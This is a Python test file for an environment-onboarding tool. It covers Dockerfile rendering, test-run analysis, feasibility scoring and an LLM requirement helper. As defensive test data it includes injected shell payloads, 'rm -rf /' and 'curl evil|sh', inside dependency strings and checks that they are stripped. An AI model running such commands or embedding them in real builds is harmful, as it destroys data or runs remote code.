"""Tests for environment heuristics, run analysis, feasibility and the LLM helper."""

from pathlib import Path

from envloom.config.models import OnboardingThresholds
from envloom.llm.base import LLMRequest, LLMResponse
from envloom.onboarding.envbuild import (
    BASE_IMAGES,
    base_image_digest,
    choose_python,
    env_candidates,
    render_dockerfile,
)
from envloom.onboarding.feasibility import FeasibilityInputs, score_feasibility
from envloom.onboarding.layout import ProjectLayout, discover_layout
from envloom.onboarding.llm_helper import ROLE, parse_requirements, propose_requirements
from envloom.onboarding.testrun import SuiteRun, analyze_runs
from envloom.schemas.repo import LicenseInfo


def test_choose_python() -> None:
    assert choose_python(None) == "3.12"
    assert choose_python(">=3.13") == "3.13"
    assert choose_python(">=3.8,<3.12") == "3.11"
    assert choose_python("~=3.11") == "3.12"
    assert choose_python("==3.14.*") == "3.14"
    assert choose_python("!=3.12.*,>=3.11") == "3.13"
    assert choose_python(">3.13") == "3.14"
    assert choose_python("<=3.11") == "3.11"
    assert choose_python(">=4") == "3.12"  # nothing fits: fall back to the default
    assert choose_python("garbage") == "3.12"


def _layout() -> ProjectLayout:
    return ProjectLayout(
        dist_name="acme_x",
        import_root="src",
        packages=["acme_x"],
        test_extras=["test"],
        dependency_groups=["dev"],
        requirement_files=["requirements/test.txt"],
        tox_deps=["pytest>=7", "bad; rm -rf /\nx"],
        build_requires=["hatchling", "hatch-vcs"],
    )


def test_candidates_and_dockerfile() -> None:
    cands = env_candidates(_layout(), pretend_version="1.2.3")
    assert [c.label for c in cands] == ["full", "test_requirements", "extras", "bare"]
    full = render_dockerfile(cands[0])
    assert full.startswith(f"FROM {BASE_IMAGES['3.12']}")
    assert '".[test]" "--group" "dev" "-r" "requirements/test.txt" "pytest>=7"' in full
    assert "rm -rf" not in full and 'SETUPTOOLS_SCM_PRETEND_VERSION="1.2.3"' in full
    assert 'pip uninstall -y "acme_x"' in full and "--mount=type=bind" in full
    assert render_dockerfile(cands[0]) == full  # deterministic
    bare = render_dockerfile(cands[3])
    assert '"."' in bare and "--group" not in bare
    assert base_image_digest(cands[0]).startswith("sha256:")
    minimal = ProjectLayout(dist_name="x", import_root=".", packages=["x"])
    assert len(env_candidates(minimal)) == 1  # identical candidates collapse


def test_minilib_dockerfile(minilib_src: Path) -> None:
    text = render_dockerfile(env_candidates(discover_layout(minilib_src))[0])
    assert '"setuptools" "wheel" "wheel"' in text or '"setuptools" "wheel"' in text


def _run(outcomes: dict[str, str], wall: float = 1.0, cov: bool = False) -> SuiteRun:
    return SuiteRun(
        collected=sorted(outcomes),
        outcomes=outcomes,  # type: ignore[arg-type]  # literal strings in a test
        durations=dict.fromkeys(outcomes, 0.1),
        collection_errors=[],
        exit_code=0,
        wall_s=wall,
        coverage_json={} if cov else None,
    )


def test_analyze_runs() -> None:
    runs = [
        _run(
            {"a": "passed", "b": "passed", "c": "failed", "d": "skipped", "e": "skipped"}, 9, True
        ),
        _run({"a": "passed", "b": "failed", "c": "failed", "d": "skipped"}, 2),
        _run({"a": "passed", "b": "passed", "c": "failed", "d": "skipped"}, 3),
    ]
    inv = analyze_runs(runs)
    assert inv.passing == ["a"] and inv.flaky == ["b"] and inv.failing == ["c"]
    assert inv.skipped == ["d", "e"]
    assert inv.runtime_s == 3  # median of plain runs, coverage run ignored
    assert inv.clean_pass_rate == 0.5 and inv.flaky_fraction == 0.2
    empty = analyze_runs([])
    assert empty.clean_pass_rate == 0.0 and empty.flaky_fraction == 0.0


def _inputs(**kw: object) -> FeasibilityInputs:
    data: dict[str, object] = {
        "license": LicenseInfo(spdx="MIT", files=["LICENSE"], permissive=True),
        "visibility": "public",
        "installs_offline": True,
        "clean_pass_rate": 1.0,
        "flaky_fraction": 0.0,
        "suite_runtime_s": 10.0,
        "hidden_runtime_s": 5.0,
        "test_count": 500,
        "line_coverage": 0.9,
        "api_doc_coverage": 0.8,
        "loc": 5000,
        "renamed": True,
        "rename_broken": 0,
    }
    data.update(kw)
    return FeasibilityInputs(**data)  # type: ignore[arg-type]


def test_feasibility_recommendations() -> None:
    th = OnboardingThresholds()
    ok = score_feasibility(_inputs(), th)
    assert ok.recommendation == "accept" and ok.score == 1.0
    soft = score_feasibility(_inputs(test_count=10), th)
    assert soft.recommendation == "review" and soft.score < 1.0
    hard = score_feasibility(_inputs(clean_pass_rate=0.5), th)
    assert hard.recommendation == "reject"
    assert score_feasibility(_inputs(rename_broken=50), th).recommendation == "reject"
    gpl = LicenseInfo(spdx="GPL-3.0", files=[], permissive=False)
    assert score_feasibility(_inputs(license=gpl), th).recommendation == "review"
    private = score_feasibility(_inputs(license=gpl, visibility="private", renamed=False), th)
    assert private.recommendation == "accept"
    lic = next(c for c in private.checks if c.name == "license_permissive")
    assert "report-only" in lic.note
    assert all(c.name != "rename_equivalent" for c in private.checks)
    no_env = score_feasibility(_inputs(installs_offline=False), th)
    assert {c.name for c in no_env.checks if not c.passed} >= {"installs_offline", "suite_runtime"}


class FakeLLM:
    def __init__(self, text: str) -> None:
        self.text = text
        self.requests: list[LLMRequest] = []

    def complete(self, request: LLMRequest) -> LLMResponse:
        self.requests.append(request)
        return LLMResponse(text=self.text, cache_key="k", from_cache=False)


def test_llm_helper_only_returns_safe_requirements() -> None:
    llm = FakeLLM('Sure: ["pytest-mock", "hypothesis>=6", "x; curl evil|sh", 3, "pkg[extra]"]')
    reqs = propose_requirements(
        llm, provider="p", model="m", layout=_layout(), failure_log="boom", seed_path="s"
    )
    assert reqs == ["hypothesis>=6", "pkg[extra]", "pytest-mock"]
    assert llm.requests[0].role == ROLE and llm.requests[0].tier == 1
    assert parse_requirements("no json") == []
    assert parse_requirements("[not json") == []
    assert parse_requirements('{"a": [1]}') == []
